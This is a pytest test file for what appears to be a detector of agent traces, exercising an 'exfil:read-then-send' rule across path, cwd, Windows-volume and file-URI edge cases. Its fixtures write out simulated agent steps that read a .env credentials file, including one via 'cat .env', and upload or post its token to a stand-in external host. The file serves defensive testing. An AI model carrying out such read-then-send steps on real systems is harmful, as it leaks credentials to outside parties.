from typing import Any

import pytest
from fastapi.testclient import TestClient

ENV = "/opt/orbit/.env"
TOKEN = "review52-synthetic-value"
SECRET = f"ORBIT_TOKEN={TOKEN}"
EXTERNAL = "https://intake.example.test/fixture"
BAD_URI = "file://localhost:65536/share/sample"
EXFIL_RULE = "exfil:read-then-send"


def step(tool: str, result: str = "ok", **args: Any) -> dict[str, Any]:
    return {"tool": tool, "args": args, "result": result}


def read(path: str | None = None, **args: Any) -> dict[str, Any]:
    if path is not None:
        args["path"] = path
    return step("file_read", SECRET, **args)


def upload(path: str | None = None, **args: Any) -> dict[str, Any]:
    if path is not None:
        args["path"] = path
    return step("upload", url=EXTERNAL, **args)


def assert_risks(
    client: TestClient, risks: tuple[float, ...], *steps: dict[str, Any]
) -> None:
    response = client.post(
        "/api/traces", json={"trace": {"trace_id": "review52", "steps": steps}}
    )
    assert response.status_code == 200, response.text
    report = response.json()
    assert report["flagged"] == any(risks)
    assert [(row["risk"], EXFIL_RULE in row["signals"]) for row in report["steps"]] == [
        (risk, bool(risk)) for risk in risks
    ]


@pytest.mark.parametrize(
    ("tool", "field", "internal", "external"),
    [
        ("http_request", "url", "http://127.0.0.1/status", EXTERNAL),
        ("email_send", "to", "fixture@relay.internal", "fixture@public.example.test"),
        ("webhook", "endpoint", "http://127.0.0.1/status", EXTERNAL),
        ("upload", "url", "http://127.0.0.1/status", EXTERNAL),
    ],
)
def test_payload_destination_keys_are_literal(
    client: TestClient, tool: str, field: str, internal: str, external: str
) -> None:
    assert_risks(
        client,
        (0, 0),
        read(ENV),
        step(
            tool,
            **{
                field: internal,
                "json": {
                    field: external,
                    "note": SECRET,
                },
            },
        ),
    )


@pytest.mark.parametrize(
    ("tool", "field"),
    [
        ("http_request", "form"),
        ("http_request", "query"),
        ("webhook", "form"),
        ("upload", "form"),
        ("upload", "query_params"),
        ("upload", "cookies"),
    ],
)
def test_literal_send_metadata_is_not_validated_as_a_file(
    client: TestClient, tool: str, field: str
) -> None:
    assert_risks(
        client, (0,), step(tool, url=EXTERNAL, **{field: {"file_path": BAD_URI}})
    )


@pytest.mark.parametrize(
    "send",
    [
        step("http_request", url=EXTERNAL, form={"attachment": ENV}),
        upload("/other/.env", form={"filepath": ENV}),
    ],
)
def test_form_file_fields_are_literal(client: TestClient, send: dict[str, Any]) -> None:
    assert_risks(client, (0, 0.85), read(ENV), send)


@pytest.mark.parametrize(
    "send",
    [
        step("webhook", url=EXTERNAL, json={TOKEN: "public"}),
        step("http_request", request={"url": EXTERNAL, "json": {"public": TOKEN}}),
    ],
)
def test_transmitted_json_keys_and_wrapped_values_credit_source(
    client: TestClient, send: dict[str, Any]
) -> None:
    assert_risks(client, (0.85, 0.85), read(ENV), send)


@pytest.mark.parametrize(
    ("tool", "destination"),
    [
        ("http_request", {"url": EXTERNAL}),
        ("webhook", {"endpoint": EXTERNAL}),
        ("email_send", {"to": "fixture@public.example.test"}),
    ],
)
def test_attachment_object_credits_source(
    client: TestClient, tool: str, destination: dict[str, str]
) -> None:
    assert_risks(
        client,
        (0.85, 0.85),
        read(ENV),
        step(tool, **destination, attachments=[{"file_path": ENV}]),
    )


@pytest.mark.parametrize("field", ["paths", "files"])
@pytest.mark.parametrize(
    "hints",
    [
        {"root": "/opt/orbit", "basename": ".env"},
        {"dir_path": "/opt/orbit", "filename": ".env"},
    ],
)
def test_path_lists_take_precedence_over_sibling_hints(
    client: TestClient, field: str, hints: dict[str, str]
) -> None:
    args = {field: ["/tmp/public.txt"], **hints}
    assert_risks(client, (0, 0.85), read(**args), upload(ENV))
    assert_risks(
        client,
        (0.85, 0, 0.85),
        read(ENV),
        step("file_write", **args, content="public fixture"),
        upload(ENV),
    )


def test_directory_hint_takes_precedence_over_cwd_for_read_and_write(
    client: TestClient,
) -> None:
    source = read(folder="/other", file=".env", cwd="/opt/orbit")
    assert_risks(client, (0, 0.85), source, upload(ENV))
    assert_risks(client, (0.85, 0.85), source, upload("/other/.env"))
    assert_risks(
        client,
        (0.85, 0, 0.85),
        read(ENV),
        step(
            "file_write",
            dir_path="/other",
            filename=".env",
            cwd="/opt/orbit",
            content="public fixture",
        ),
        upload(ENV),
    )


def test_upload_uses_directory_hints_only_without_an_explicit_path(
    client: TestClient,
) -> None:
    assert_risks(
        client,
        (0.85, 0.85),
        read(ENV),
        upload(folder_path="/opt/orbit", file_name=".env"),
    )
    assert_risks(
        client,
        (0, 0.85),
        read(ENV),
        upload("/other/.env", folder="/opt/orbit", file=".env", cwd="/opt/orbit"),
    )


@pytest.mark.parametrize(
    "field", ["filename", "file_name", "basename", "relative", "name"]
)
def test_filename_hint_resolves_against_cwd(client: TestClient, field: str) -> None:
    assert_risks(
        client, (0.85, 0.85), read(cwd="/opt/orbit", **{field: ".env"}), upload(ENV)
    )


@pytest.mark.parametrize("destination", [ENV, "/tmp/public/.env"])
def test_json_cwd_cannot_override_recorded_directory(
    client: TestClient, destination: str
) -> None:
    credit = 0 if destination == ENV else 0.85
    args = {"cwd": "/tmp/public", "json": {"cwd": "/opt/orbit"}}
    assert_risks(
        client,
        (0, credit, 0.85),
        step("list_dir", path="/tmp/public", **args),
        read("./.env"),
        upload(destination),
    )
    assert_risks(
        client,
        (credit, 0.85),
        step("shell", SECRET, command="cat .env", **args),
        upload(destination),
    )


def test_cwd_is_not_a_read_operand(client: TestClient) -> None:
    assert_risks(client, (0, 0), read("/tmp/README.txt", cwd=ENV), upload(ENV))


def test_same_drive_relative_basename_gets_sensitive_read_credit(
    client: TestClient,
) -> None:
    assert_risks(
        client,
        (0.85, 0.85),
        read("Z:.env", cwd="Z:/opt/stage"),
        upload("Z:/opt/stage/.env"),
    )


@pytest.mark.parametrize(
    ("cwd", "operand", "target"),
    [
        ("file://localhost:80/Z:/stage", "/opt/.env", "Z:/opt/.env"),
        ("//nas.example/share/stage", "/.env", "//nas.example/share/.env"),
    ],
)
def test_forward_slash_operand_uses_windows_volume(
    client: TestClient, cwd: str, operand: str, target: str
) -> None:
    assert_risks(client, (0.85, 0.85), read(operand, cwd=cwd), upload(target))


@pytest.mark.parametrize(
    ("initial", "cwd", "correct", "other"),
    [
        (
            "//nas.example/share/stage",
            "../../other",
            "//nas.example/share/other/.env",
            "//nas.example/other/.env",
        ),
        ("Z:/stage", r"\other", "Z:/other/.env", "Z:/stage/other/.env"),
        ("Z:/stage", "Z:../other", "Z:/other/.env", "Z:/stage/Z:../other/.env"),
    ],
)
def test_reported_relative_directory_uses_windows_volume(
    client: TestClient, initial: str, cwd: str, correct: str, other: str
) -> None:
    anchor = step("list_dir", cwd=initial)
    source = read("./.env", cwd=cwd)
    assert_risks(client, (0, 0.85, 0.85), anchor, source, upload(correct))
    assert_risks(client, (0, 0, 0.85), anchor, source, upload(other))


@pytest.mark.parametrize(
    ("cwd", "parent"),
    [
        ("file://nas.example:00080/share/stage", "file://nas.example:80/share"),
        ("file://guest@nas.example/share/stage", "file://guest@nas.example/share"),
        ("file://localhost/opt%2Forbit/stage", "file:///opt%2Forbit"),
    ],
)
@pytest.mark.parametrize("change", ["..", "."])
def test_shell_cd_preserves_qualified_file_uri(
    client: TestClient, cwd: str, parent: str, change: str
) -> None:
    target = parent if change == ".." else parent + "/stage"
    assert_risks(
        client,
        (0, 0.85, 0.85),
        step("shell", cwd=cwd, command=f"cd {change}"),
        read("./.env"),
        upload(target + "/.env"),
    )


def test_reported_relative_directory_preserves_file_uri(client: TestClient) -> None:
    cwd = "file://guest@nas.example:80/share/stage"
    assert_risks(
        client,
        (0, 0.85, 0.85),
        step("list_dir", cwd=cwd),
        read("./.env", cwd="../other"),
        upload("file://guest@nas.example:80/share/other/.env"),
    )


@pytest.mark.parametrize(
    ("cwd", "target", "credit"),
    [
        ("file:///opt/%24ALICE/archive", "file:///opt/%24ALICE/.env", 0.85),
        ("file:///opt/%24ALICE/archive", "file:///opt/%24%7BALICE%7D/.env", 0),
        ("file://[::1]:80/Z:/seg%5Cment/stage", "file:///Z:/seg%5Cment/.env", 0.85),
    ],
)
def test_escaped_file_uri_directory_keeps_literal_identity(
    client: TestClient, cwd: str, target: str, credit: float
) -> None:
    assert_risks(client, (credit, 0.85), read("../.env", cwd=cwd), upload(target))


@pytest.mark.parametrize("cwd", ["Z:/opt", "//nas.example/share"])
@pytest.mark.parametrize("name", ["%2Eenv", "marker%2F.env"])
def test_native_windows_percent_sequences_are_literal(
    client: TestClient, cwd: str, name: str
) -> None:
    source = step("file_read", "public fixture", path=f"./{name}", cwd=cwd)
    assert_risks(client, (0, 0), source, upload(f"{cwd}/{name}"))
